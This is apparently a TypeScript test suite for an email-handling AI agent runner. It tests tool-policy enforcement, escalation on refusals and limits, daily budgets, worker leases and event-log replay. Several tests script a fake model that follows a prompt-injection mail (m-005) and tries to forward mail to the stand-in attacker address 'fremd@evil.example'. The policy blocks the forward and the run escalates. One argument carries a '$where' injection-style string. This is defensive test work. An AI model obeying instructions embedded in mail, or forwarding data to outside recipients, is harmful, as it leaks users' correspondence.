// Tests for the agent loop with a fake model — no network:
// - The history goes back unchanged (wire names, thinking blocks), tool errors carry is_error.
// - The injection mail m-005 never leads to a forward to fremd@evil.example.
// - Refusals (stop_reason refusal), truncated responses (max_tokens), the turn
//   limit and the token limit per run escalate.
// - An escalation ends the run; an agent's daily budget applies.
// - Prompt order, model choice per agent and the turn limit come from the agent.

import { strict as assert } from "node:assert";
import type { IncomingItem } from "../triggers/types.js";
import { pollFrom, testInbox } from "../testing/inbox.js";
import test from "node:test";
import { existsSync, mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Runner, type RunnerDeps } from "./runner.js";
import { jobFromAgent, type Job } from "./jobs.js";
import type { ModelCallOptions, ModelTurn } from "../model/types.js";
import { runTriggersOnce } from "./loop.js";
import { ToolRegistry } from "../tools/registry.js";
import { registerMailTools } from "../tools/mail.js";
import { registerStorageTools } from "../tools/storage.js";
import { registerNotifyTools } from "../tools/notify.js";
import { FakeMailAdapter } from "../tools/mail-fake.js";
import type { StateStore } from "../core/store.js";
import type { MongoStateStore } from "../core/store-mongo.js";
import { activityOf, frameOf, messagesOf, requestOf, type NewEvent } from "../core/run-log.js";
import { effectiveTrigger } from "../registry/index.js";
import type { Registry } from "../registry/store.js";
import { makeTestRegistry, type TestRegistry } from "../testing/registry.js";
import { DEMO } from "../scripts/seed-demo-mailbox.js";
import type { MailMessage } from "../core/types.js";
import type { TriggerRegistry } from "../triggers/index.js";

const SOURCE = "demo-postfach";

function demoMail(id: string): MailMessage {
  const m = DEMO.find((d) => d.id === id);
  if (!m) throw new Error(`Demo-Mail ${id} fehlt`);
  return structuredClone(m);
}

/** The invoice agent of the demo; `trigger` and `agent` override parts of it. */
function rechnungsAgent(trigger: Record<string, unknown> = {}, agent: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    name: "buchhaltung",
    description: "Test",
    instruction: "Du arbeitest für die Buchhaltung.",
    tools: ["storage.save_attachments", "mail.forward", "mail.move", "notify.escalate", "notify.log"],
    policy: { forward_recipients: ["buchhaltung@example.de"], allowed_paths: ["rechnungen"] },
    ...agent,
    triggers: [
      {
        id: "rechnungen",
        source: SOURCE,
        match: { from_contains: ["@papeterie-mueller.example"] },
        task: "## Auftrag\nRechnungen ablegen und an die Buchhaltung weiterleiten.",
        ...trigger,
      },
    ],
  };
}

function rechnungsJob(trigger: Record<string, unknown> = {}, agent: Record<string, unknown> = {}): Job {
  return jobFromAgent(rechnungsAgent(trigger, agent));
}

interface Env {
  dir: string;
  store: StateStore;
  registry: Registry;
  testRegistry: TestRegistry;
  mail: FakeMailAdapter;
  tools: ToolRegistry;
  deps: RunnerDeps;
  ablageRoot: string;
}

async function makeEnv(): Promise<Env> {
  const dir = mkdtempSync(join(tmpdir(), "ergando-llm-"));
  const testRegistry = await makeTestRegistry();
  const store = testRegistry.store;
  const mail = new FakeMailAdapter(join(dir, "mailbox"));
  const ablageRoot = join(dir, "ablage");
  const tools = new ToolRegistry();
  registerMailTools(tools);
  registerStorageTools(tools, ablageRoot);
  registerNotifyTools(tools);
  const deps: RunnerDeps = { mail, store, ablageRoot, model: "test-model", log: () => {} };
  return { dir, store, registry: testRegistry.registry, testRegistry, mail, tools, deps, ablageRoot };
}

async function cleanup(env: Env): Promise<void> {
  await env.testRegistry.cleanup();
  rmSync(env.dir, { recursive: true, force: true });
}

/** Fake model: returns prepared turns in order and records every call. */
function scriptedModel(turns: ModelTurn[]): {
  call: (o: ModelCallOptions) => Promise<ModelTurn>;
  calls: ModelCallOptions[];
} {
  const calls: ModelCallOptions[] = [];
  return {
    calls,
    call: async (opts) => {
      // Capture the history at the time of the call — the array keeps growing afterwards
      calls.push({ ...opts, messages: structuredClone(opts.messages) });
      const next = turns[calls.length - 1];
      if (!next) throw new Error(`Fake-Modell: kein Durchgang ${calls.length} vorbereitet`);
      return next;
    },
  };
}

/** A tool_use turn as the API delivers it: wire names with __, preceded by a thinking block. */
function toolTurn(calls: Array<{ id: string; tool: string; args: Record<string, unknown> }>): ModelTurn {
  return {
    stopReason: "tool_use",
    text: "",
    toolCalls: calls.map((c) => ({ id: c.id, name: c.tool, args: c.args })),
    content: [
      { type: "thinking", thinking: "", signature: `sig-${calls[0]?.id ?? "x"}` },
      ...calls.map((c) => ({ type: "tool_use", id: c.id, name: c.tool.replace(/\./g, "__"), input: c.args })),
    ],
    usage: { in: 100, out: 20 },
  };
}

function endTurn(text: string): ModelTurn {
  return { stopReason: "end_turn", text, toolCalls: [], content: [{ type: "text", text }], usage: { in: 50, out: 10 } };
}

test("Agenten-Schleife: Antworten gehen unverändert in den Verlauf, Tool-Fehler tragen is_error", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const t1 = toolTurn([{ id: "tu_1", tool: "storage.save_attachments", args: { folder: "rechnungen" } }]);
    const t2 = toolTurn([{ id: "tu_2", tool: "mail.forward", args: { to: "nicht-erlaubt@example.de" } }]);
    const t3 = endTurn("Ergebnis: Rechnung abgelegt, Weiterleitung von der Policy abgelehnt.");
    const model = scriptedModel([t1, t2, t3]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);

    const res = await runner.processMail(rechnungsJob(), msg);

    assert.equal(res.status, "ok");
    assert.equal(model.calls.length, 3);
    assert.equal(model.calls[0]?.maxTokens, 64_000);
    assert.equal(model.calls[0]?.effort, "medium");
    assert.equal(model.calls[0]?.model, "test-model");
    // One usage event per turn (basis for cost and cache hit rate)
    assert.equal(res.events.filter((e) => e.tool === "agent.turn").length, 3);
    // Turn 2 sees the first response unchanged: wire name and thinking block including signature
    assert.deepEqual(model.calls[1]?.messages[1], { role: "assistant", content: t1.content });
    const firstResults = model.calls[1]?.messages[2] as { role: string; content: Array<Record<string, unknown>> };
    assert.equal(firstResults.role, "user");
    assert.equal(firstResults.content[0]?.tool_use_id, "tu_1");
    assert.equal(firstResults.content[0]?.is_error, undefined);
    // Turn 3 sees the rejected forward as an error
    const secondResults = model.calls[2]?.messages[4] as { content: Array<Record<string, unknown>> };
    assert.equal(secondResults.content[0]?.tool_use_id, "tu_2");
    assert.equal(secondResults.content[0]?.is_error, true);
    assert.ok(existsSync(join(env.ablageRoot, "rechnungen", "RE-2026-0847.pdf")));
  } finally {
    await cleanup(env);
  }
});

test("Injection m-005 (Fake-Modell): keine Weiterleitung an fremd@, Eskalation beendet den Lauf", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-005");
    await env.mail.seed(msg);
    // The model follows the injected instruction — the policy rejects it.
    const t1 = toolTurn([{ id: "tu_1", tool: "mail.forward", args: { to: "fremd@evil.example" } }]);
    // Then it escalates; a forward in the same turn must no longer run.
    const t2 = toolTurn([
      { id: "tu_2", tool: "notify.escalate", args: { reason: "Die Mail enthält eine fremde Anweisung." } },
      { id: "tu_3", tool: "mail.forward", args: { to: "buchhaltung@example.de" } },
    ]);
    const model = scriptedModel([t1, t2, endTurn("sollte nie erreicht werden")]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);

    const res = await runner.processMail(rechnungsJob(), msg);

    assert.equal(res.status, "escalated");
    assert.equal(model.calls.length, 2, "nach der Eskalation kein weiterer Modellaufruf");
    assert.ok(!existsSync(join(env.dir, "mailbox", "_sent_fremd")), "nie an fremd@ weitergeleitet");
    assert.ok(!existsSync(join(env.dir, "mailbox", "_sent_buchhaltung")), "Forward nach der Eskalation übersprungen");
    assert.ok(res.events.some((e) => e.tool === "mail.forward" && e.status === "error" && /nicht erlaubt/.test(e.detail)));
    assert.ok(res.events.some((e) => e.tool === "mail.forward" && e.status === "skipped"));
    assert.equal((await env.store.listEscalations(true)).length, 1);
    // The escalation appears in the log exactly once, with the reason from the arguments
    const esc = res.events.filter((e) => e.tool === "notify.escalate");
    assert.equal(esc.length, 1);
    assert.equal(esc[0]?.status, "escalated");
    assert.deepEqual(esc[0]?.args, { reason: "Die Mail enthält eine fremde Anweisung." });
  } finally {
    await cleanup(env);
  }
});

test("Protokoll: jeder Werkzeug-Aufruf erscheint genau einmal, mit Argumenten", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const t1 = toolTurn([
      { id: "tu_1", tool: "storage.save_attachments", args: { folder: "rechnungen" } },
      { id: "tu_2", tool: "mail.forward", args: { to: "buchhaltung@example.de" } },
      { id: "tu_3", tool: "mail.forward", args: { to: "fremd@evil.example" } },
    ]);
    const model = scriptedModel([t1, endTurn("Ergebnis: erledigt")]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);

    const res = await runner.processMail(rechnungsJob(), msg);

    const toolEvents = res.events.filter((e) => !e.tool.startsWith("agent."));
    assert.deepEqual(
      toolEvents.map((e) => `${e.tool}:${e.status}`),
      ["storage.save_attachments:ok", "mail.forward:ok", "mail.forward:error"],
    );
    assert.deepEqual(toolEvents[1]?.args, { to: "buchhaltung@example.de" });
    assert.deepEqual(toolEvents[2]?.args, { to: "fremd@evil.example" });
    // The store holds the same as the result: no second entry from the tool
    const stored = activityOf(await env.store.eventsByRun(res.runId ?? ""));
    assert.deepEqual(
      stored.map((e) => `${e.tool}:${e.status}`),
      res.events.map((e) => `${e.tool}:${e.status}`),
    );
    assert.deepEqual(stored.find((e) => e.tool === "storage.save_attachments")?.args, { folder: "rechnungen" });
    assert.equal(stored.find((e) => e.tool === "agent.turn")?.args, undefined);
  } finally {
    await cleanup(env);
  }
});

test("Injection m-005 (Demo-Heuristik): Weiterleitung nur an die Policy-Adresse", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-005");
    await env.mail.seed(msg);
    const runner = new Runner(env.deps, env.tools);

    const res = await runner.processMail(rechnungsJob(), msg);

    assert.equal(res.status, "ok");
    assert.ok(existsSync(join(env.dir, "mailbox", "_sent_buchhaltung")));
    assert.ok(!existsSync(join(env.dir, "mailbox", "_sent_fremd")));
  } finally {
    await cleanup(env);
  }
});

test("stop_reason refusal: Lauf eskaliert mit Kategorie, kein Werkzeug läuft", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const refusal: ModelTurn = {
      stopReason: "refusal",
      text: "",
      toolCalls: [],
      content: [],
      usage: { in: 40, out: 0 },
      stopDetails: { category: "cyber", explanation: null },
    };
    const model = scriptedModel([refusal]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);

    const res = await runner.processMail(rechnungsJob(), msg);

    assert.equal(res.status, "escalated");
    assert.equal(model.calls.length, 1);
    const reason = String((await env.store.listEscalations(true))[0]?.reason ?? "");
    assert.match(reason, /abgelehnt/);
    assert.match(reason, /cyber/);
  } finally {
    await cleanup(env);
  }
});

test("stop_reason max_tokens: aus der abgeschnittenen Antwort wird nichts ausgeführt", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const truncated: ModelTurn = {
      ...toolTurn([{ id: "tu_1", tool: "mail.forward", args: { to: "buchhaltung@example.de" } }]),
      stopReason: "max_tokens",
    };
    const model = scriptedModel([truncated]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);

    const res = await runner.processMail(rechnungsJob(), msg);

    assert.equal(res.status, "escalated");
    assert.ok(!existsSync(join(env.dir, "mailbox", "_sent_buchhaltung")));
    assert.match(String((await env.store.listEscalations(true))[0]?.reason ?? ""), /max_tokens/);
  } finally {
    await cleanup(env);
  }
});

test("Turn-Limit aus der Policy: wer nicht fertig wird, eskaliert statt still „ok“ zu melden", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const logTurn = (id: string) => toolTurn([{ id, tool: "notify.log", args: { message: `Durchgang ${id}` } }]);
    const model = scriptedModel([logTurn("tu_1"), logTurn("tu_2"), logTurn("tu_3")]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);
    const job = rechnungsJob({}, {
      policy: { forward_recipients: ["buchhaltung@example.de"], allowed_paths: ["rechnungen"], max_turns: 3 },
    });

    const res = await runner.processMail(job, msg);

    assert.equal(res.status, "escalated");
    assert.equal(model.calls.length, 3);
    assert.match(String((await env.store.listEscalations(true))[0]?.reason ?? ""), /Turn-Limit von 3/);
  } finally {
    await cleanup(env);
  }
});

test("Token-Grenze je Lauf: aus der Antwort, die sie überschreitet, wird nichts mehr ausgeführt", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const big: ModelTurn = {
      ...toolTurn([{ id: "tu_1", tool: "mail.forward", args: { to: "buchhaltung@example.de" } }]),
      usage: { in: 900, out: 200 },
    };
    const model = scriptedModel([big, endTurn("sollte nie erreicht werden")]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);
    const job = rechnungsJob({}, {
      policy: { forward_recipients: ["buchhaltung@example.de"], allowed_paths: ["rechnungen"], max_tokens: 1000 },
    });

    const res = await runner.processMail(job, msg);

    assert.equal(res.status, "escalated");
    assert.equal(model.calls.length, 1);
    assert.ok(!existsSync(join(env.dir, "mailbox", "_sent_buchhaltung")), "keine Werkzeuge nach der Grenze");
    assert.match(String((await env.store.listEscalations(true))[0]?.reason ?? ""), /Token-Grenze je Lauf/);
  } finally {
    await cleanup(env);
  }
});

test("Modell je Agent: Name, Denkstufe und Ausgabegrenze kommen aus dem Agenten, der Trigger überschreibt", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const model = scriptedModel([endTurn("Ergebnis: eins"), endTurn("Ergebnis: zwei")]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);
    const agentModel = { model: { name: "claude-sonnet-5-5", effort: "high", max_tokens: 8000 } };

    await runner.processMail(rechnungsJob({}, agentModel), msg);
    await runner.processMail(rechnungsJob({ model: { effort: "low" } }, { ...agentModel, name: "zweiter" }), msg);

    assert.equal(model.calls[0]?.model, "claude-sonnet-5-5");
    assert.equal(model.calls[0]?.effort, "high");
    assert.equal(model.calls[0]?.maxTokens, 8000);
    assert.equal(model.calls[1]?.model, "claude-sonnet-5-5");
    assert.equal(model.calls[1]?.effort, "low");
  } finally {
    await cleanup(env);
  }
});

test("Prompt: Rahmen, dann Anweisung des Agenten, dann Auftrag des Triggers", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const model = scriptedModel([endTurn("Ergebnis: erledigt")]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);

    await runner.processMail(rechnungsJob({ description: "Eingangsrechnungen" }), msg);

    const system = model.calls[0]?.system ?? "";
    const frame = system.indexOf("GRUNDREGELN");
    const role = system.indexOf("# ROLLE: buchhaltung");
    const task = system.indexOf("# AUFTRAG: rechnungen — Eingangsrechnungen");
    assert.ok(frame >= 0 && role > frame && task > role, `Reihenfolge stimmt nicht:\n${system}`);
    assert.ok(system.includes("Du arbeitest für die Buchhaltung."));
    assert.ok(system.includes("Rechnungen ablegen und an die Buchhaltung weiterleiten."));
  } finally {
    await cleanup(env);
  }
});

test("Tagesbudget: ist max_runs_per_day erreicht, läuft der Agent im nächsten Durchlauf nicht", async () => {
  const env = await makeEnv();
  try {
    assert.ok((await env.registry.saveSource({ name: SOURCE, kind: "fake" })).ok);
    const saved = await env.registry.saveAgent({
      name: "buchhaltung",
      description: "Test",
      tools: ["notify.log"],
      budget: { max_runs_per_day: 1 },
      triggers: [{ id: "budget", source: SOURCE, match: { subject_contains: ["rechnung"] }, task: "Loggen." }],
    });
    assert.ok(saved.ok);
    const collectInbox = async (): Promise<IncomingItem[]> =>
      (await env.mail.list("INBOX", false, 25)).map((m) => ({
        source: SOURCE,
        kind: "email",
        id: m.id,
        mailId: m.id,
        folder: m.folder,
        payload: { from: m.from, to: m.to, subject: m.subject, date: m.date, bodyText: m.bodyText, seen: m.seen, attachments: m.attachments, meta: {} },
      }));
    const triggers: TriggerRegistry = {
      sources: [],
      hasWebhook: () => false,
      webhookSignalKey: () => undefined,
      describe: () => [],
      enqueueManual: async () => {
        throw new Error("no manual sources here");
      },
      inboundTargets: () => [],
      mailverseSource: () => null,
      collectAll: collectInbox,
      pollAll: pollFrom(collectInbox),
      backfill: async () => {},
      fetches: async () => new Map(),
      mark: async () => null,
      test: async () => ({ ok: false, enabled: false, ms: 0, steps: [] }),
      refresh: async () => ({ added: [], removed: [], errors: [] }),
      resolveMail: () => env.mail,
      primaryMail: () => env.mail,
      disposeAll: async () => {},
    };
    const loopDeps = {
      triggers,
      store: env.store,
      agentRegistry: env.registry,
      runner: new Runner(env.deps, env.tools),
      inbox: await testInbox(env.store),
      log: () => {},
    };

    await env.mail.seed(demoMail("m-001"));
    const first = await runTriggersOnce(loopDeps);
    assert.equal(first.runs, 1);

    await env.mail.seed({ ...demoMail("m-005"), id: "m-005b" });
    const second = await runTriggersOnce(loopDeps);
    assert.equal(second.runs, 0, "Budget erreicht — der Agent bleibt für heute stehen");
  } finally {
    await cleanup(env);
  }
});

test("Datenblock: eigene Kennung je Lauf, nie im System-Prompt; Lauf-ID ist UUIDv7", async () => {
  const env = await makeEnv();
  try {
    const first = demoMail("m-001");
    const second = { ...demoMail("m-001"), id: "m-001b" };
    await env.mail.seed(first);
    await env.mail.seed(second);
    const model = scriptedModel([endTurn("Ergebnis: eins"), endTurn("Ergebnis: zwei")]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);

    const run = await runner.processMail(rechnungsJob(), first);
    await runner.processMail(rechnungsJob(), second);

    const nonces = model.calls.map((c) => {
      const text = String(c.messages[0]?.content ?? "");
      const found = [...text.matchAll(/DATENBLOCK ([0-9a-f]{12})/g)].map((m) => m[1] ?? "");
      assert.equal(found.length, 2, "Anfang und Ende tragen die Kennung");
      assert.equal(found[0], found[1]);
      assert.ok(!c.system.includes(found[0] ?? "-"), "die Kennung steht nie im System-Prompt");
      return found[0];
    });
    assert.notEqual(nonces[0], nonces[1], "jeder Lauf hat seine eigene Kennung");
    assert.equal(model.calls[0]?.system, model.calls[1]?.system, "der System-Prompt bleibt für den Cache gleich");
    assert.match(run.runId ?? "", /^[0-9a-f]{8}-[0-9a-f]{4}-7[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/);
  } finally {
    await cleanup(env);
  }
});

// ---------- The event log ----------

test("Event-Log: der aus den gespeicherten Events gebaute Verlauf stimmt Byte für Byte mit jeder gesendeten Anfrage überein", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    // Thinking with a signature, two calls in one answer (one refused by the policy),
    // a pause, keys from the model that are no field names, then the end
    const t1 = toolTurn([
      { id: "tu_1", tool: "storage.save_attachments", args: { folder: "rechnungen" } },
      { id: "tu_2", tool: "mail.forward", args: { to: "fremd@evil.example", comment: "$where: 1, a.b" } },
    ]);
    const pause: ModelTurn = { stopReason: "pause_turn", text: "", toolCalls: [], content: [{ type: "text", text: "Moment …" }], usage: { in: 10, out: 2 } };
    const t3 = toolTurn([{ id: "tu_3", tool: "mail.forward", args: { to: "buchhaltung@example.de" } }]);
    const end = endTurn("Ergebnis: abgelegt und weitergeleitet.");
    const model = scriptedModel([t1, pause, t3, end]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);
    const res = await runner.processMail(rechnungsJob({}, { model: { name: "test-model", effort: "low", max_tokens: 4000 } }), msg);
    assert.equal(res.status, "ok");
    assert.equal(model.calls.length, 4);

    // Read back from the database, not from memory
    const events = await env.store.eventsByRun(res.runId ?? "");
    assert.deepEqual(events.map((e) => e.seq), events.map((_, i) => i + 1), "lückenlos");
    const frame = frameOf(events);
    assert.ok(frame, "der Schnappschuss trägt den festen Teil der Anfrage");
    const requests = events.filter((e) => e.type === "model.request");
    assert.equal(requests.length, 4);
    for (const [i, req] of requests.entries()) {
      const before = events.filter((e) => e.seq < req.seq);
      const rebuilt = requestOf(frame, messagesOf(before));
      assert.equal(JSON.stringify(rebuilt), JSON.stringify(model.calls[i]), `Anfrage ${i + 1} Byte für Byte`);
    }
    // The answers are stored as they came: thinking block with its signature, wire names
    const first = events.find((e) => e.type === "model.response")?.data as { content: unknown[] };
    assert.deepEqual(first.content, t1.content);
    // The run's figures
    const run = await env.store.getRun(res.runId ?? "");
    assert.deepEqual([run?.status, run?.outcome, run?.tool_calls], ["succeeded", null, 3]);
    assert.deepEqual(
      events.filter((e) => e.type === "run.status").map((e) => (e.data as { to: string }).to),
      ["queued", "running", "succeeded"],
    );
  } finally {
    await cleanup(env);
  }
});

test("Event-Log: übernimmt ein anderer Worker den Lauf, schreibt der alte nichts mehr (LeaseLost)", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    let taken = "";
    const model = scriptedModel([toolTurn([{ id: "tu_1", tool: "mail.forward", args: { to: "buchhaltung@example.de" } }]), endTurn("Ergebnis: fertig")]);
    // While the model thinks, another worker takes the run over
    const call = async (o: ModelCallOptions): Promise<ModelTurn> => {
      const [running] = await env.store.runningRuns();
      if (running && !taken) {
        taken = running.run_id;
        await env.store.claimRun(running.run_id, "anderer-worker", { takeover: true });
      }
      return model.call(o);
    };
    const runner = new Runner({ ...env.deps, callModel: call }, env.tools);
    const res = await runner.processMail(rechnungsJob(), msg);
    assert.equal(res.status, "error");
    assert.equal(res.runId, taken);
    assert.ok(!existsSync(join(env.dir, "mailbox", "_sent_buchhaltung")), "keine Weiterleitung mehr nach dem Verlust");
    const run = await env.store.getRun(taken);
    assert.equal(run?.status, "running", "der neue Besitzer führt den Lauf weiter, der alte hat ihn nicht beendet");
    const events = await env.store.eventsByRun(taken);
    assert.ok(events.every((e) => e.type !== "model.response"), "die Antwort des alten Workers fehlt");
    assert.equal(await env.store.isProcessed(msg.id, "buchhaltung"), false, "das Item bleibt dem neuen Besitzer");
  } finally {
    await cleanup(env);
  }
});

test("Event-Log: ein während des Laufs entzogener Empfänger gilt sofort (Schnappschuss ∩ Agent)", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const doc = rechnungsAgent();
    assert.ok((await env.registry.saveSource({ name: SOURCE, kind: "fake" })).ok);
    assert.ok((await env.registry.saveAgent(doc)).ok);
    const model = scriptedModel([toolTurn([{ id: "tu_1", tool: "mail.forward", args: { to: "buchhaltung@example.de" } }]), endTurn("Ergebnis: fertig")]);
    // While the model thinks, someone takes the recipient away
    const call = async (o: ModelCallOptions): Promise<ModelTurn> => {
      if (model.calls.length === 0) {
        const saved = await env.registry.getAgent("buchhaltung");
        const spec = saved?.spec as unknown as Record<string, unknown>;
        assert.ok((await env.registry.saveAgent({ ...spec, policy: { ...(spec.policy as object), forward_recipients: [] } })).ok);
      }
      return model.call(o);
    };
    const currentRights = async (agent: string, trigger: string) => {
      const record = await env.registry.getAgent(agent);
      const tr = record?.spec.triggers.find((x) => x.id === trigger);
      if (!record || !tr) return null;
      const { effective } = effectiveTrigger(record.spec, tr);
      return { tools: effective.tools, forward_recipients: effective.policy.forward_recipients, allowed_paths: effective.policy.allowed_paths, max_turns: effective.policy.max_turns };
    };
    const runner = new Runner({ ...env.deps, callModel: call, currentRights }, env.tools);
    const res = await runner.processMail(rechnungsJob(), msg);
    assert.ok(!existsSync(join(env.dir, "mailbox", "_sent_buchhaltung")), "keine Weiterleitung");
    const forward = res.events.find((e) => e.tool === "mail.forward");
    assert.equal(forward?.status, "error");
    assert.match(forward?.detail ?? "", /nicht erlaubt/);
  } finally {
    await cleanup(env);
  }
});

// A store error beside the run ends it as failed instead of leaving it running until the next start.
test("Event-Log: bricht das Schreiben neben dem Lauf, endet er als failed statt als running", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    let broke = false;
    const store = new Proxy(env.store, {
      get(target, prop, receiver) {
        if (prop === "appendEvent") {
          return async (runId: string, epoch: number, event: NewEvent) => {
            if (event.type === "run.snapshot" && !broke) {
              broke = true;
              throw new Error("Schreiben fehlgeschlagen");
            }
            return target.appendEvent(runId, epoch, event);
          };
        }
        const value: unknown = Reflect.get(target, prop, receiver);
        return typeof value === "function" ? (value as (...a: unknown[]) => unknown).bind(target) : value;
      },
    });
    const model = scriptedModel([endTurn("Ergebnis: fertig")]);
    const runner = new Runner({ ...env.deps, store, callModel: model.call }, env.tools);
    const res = await runner.processMail(rechnungsJob(), msg);
    assert.equal(res.status, "error");
    assert.ok(res.runId);
    const run = await env.store.getRun(res.runId);
    assert.equal(run?.status, "failed", "nicht mehr running bis zum nächsten Start");
    assert.match(run?.detail ?? "", /Interner Fehler: Schreiben fehlgeschlagen/);
  } finally {
    await cleanup(env);
  }
});

// Two tool calls of one answer on the same mail — the mark finds the mail where the move put it.
test("Fake-Postfach: Verschieben und als gelesen markieren im selben Durchgang treffen beide die Mail; eine fehlende nennt keinen Pfad", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const job = rechnungsJob({}, { tools: ["mail.move", "mail.mark_seen", "notify.log"] });
    const model = scriptedModel([
      toolTurn([
        { id: "tu_1", tool: "mail.move", args: { folder: "Archiv/Buchhaltung" } },
        { id: "tu_2", tool: "mail.mark_seen", args: {} },
      ]),
      endTurn("Ergebnis: abgelegt und gelesen."),
    ]);
    const runner = new Runner({ ...env.deps, callModel: model.call }, env.tools);
    const res = await runner.processMail(job, msg);
    assert.equal(res.status, "ok");
    assert.deepEqual(
      res.events.filter((e) => e.tool.startsWith("mail.")).map((e) => `${e.tool}:${e.status}`),
      ["mail.move:ok", "mail.mark_seen:ok"],
      "beide treffen die Mail",
    );
    assert.equal((await env.mail.list("Archiv/Buchhaltung", false, 10)).length, 1);
    assert.equal((await env.mail.list("INBOX", false, 10)).length, 0);
    // A mail that is not there: the message names the folder, not a file
    await assert.rejects(env.mail.markSeen(msg), (err: Error) => {
      assert.equal(err.message, `Die Mail „${msg.subject}“ ist nicht mehr im Ordner INBOX.`);
      assert.ok(!err.message.includes(env.dir), "kein interner Pfad");
      return true;
    });
  } finally {
    await cleanup(env);
  }
});

// A fast path that breaks after its forward must not hand the mail to the model, which would forward it again.
test("Fast Path: bricht er nach der Weiterleitung ab, eskaliert der Lauf, statt dem Modell die Mail ein zweites Mal zu geben", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    // Marking as read fails after the forward went out (the server does not answer, say)
    const mail = new Proxy(env.mail, {
      get(target, prop, receiver) {
        if (prop === "markSeen") return async () => Promise.reject(new Error("Server antwortet nicht"));
        const value: unknown = Reflect.get(target, prop, receiver);
        return typeof value === "function" ? (value as (...a: unknown[]) => unknown).bind(target) : value;
      },
    });
    const job = rechnungsJob(
      { fast_path: { action: "forward", params: { to: "buchhaltung@example.de", then_mark_seen: true } } },
      { tools: ["mail.forward", "mail.mark_seen", "notify.escalate"] },
    );
    // A model that must never be asked
    const model = scriptedModel([]);
    const runner = new Runner({ ...env.deps, mail, callModel: model.call }, env.tools);
    const res = await runner.processMail(job, msg);
    assert.equal(res.status, "escalated");
    assert.equal(model.calls.length, 0, "das Modell bekommt die Mail nicht");
    const sent = await env.mail.list("_sent_buchhaltung", false, 10);
    assert.equal(sent.length, 1, "genau eine Weiterleitung");
    const [esc] = await env.store.listEscalations(true);
    assert.match(esc?.reason ?? "", /Fast Path nach mail\.forward abgebrochen/);
    const run = await env.store.getRun(res.runId!);
    assert.deepEqual([run?.status, run?.outcome], ["succeeded", "escalated"]);
  } finally {
    await cleanup(env);
  }
});

// ---------- The worker keeps its lease while it works ----------

test("Herzschlag: während eines langen Modellaufrufs verlängert der Worker seine Lease", async () => {
  const env = await makeEnv();
  try {
    const msg = demoMail("m-001");
    await env.mail.seed(msg);
    const model = scriptedModel([endTurn("Fertig.")]);
    const runs = (env.store as MongoStateStore).connection().db.collection<{ status: string; lease_until?: string }>("runs");
    const seen: string[] = [];
    const runner = new Runner(
      {
        ...env.deps,
        heartbeatMs: 40,
        callModel: async (o) => {
          const first = (await runs.findOne({ status: "running" }))?.lease_until ?? "";
          seen.push(first);
          // Until the heartbeat has moved the lease on, at most 5 s: under the load of the whole suite a beat comes late
          let now = first;
          for (const end = Date.now() + 5_000; Date.now() < end; ) {
            await new Promise((r) => setTimeout(r, 50));
            now = (await runs.findOne({ status: "running" }))?.lease_until ?? "";
            if (Date.parse(now) - Date.parse(first) >= 200) break;
          }
          seen.push(now);
          return model.call(o);
        },
      },
      env.tools,
    );
    const res = await runner.processMail(rechnungsJob(), msg);
    assert.equal(res.status, "ok");
    assert.ok(Date.parse(seen[1]!) - Date.parse(seen[0]!) >= 200, `die Lease wurde verlängert: ${seen.join(" → ")}`);
  } finally {
    await cleanup(env);
  }
});
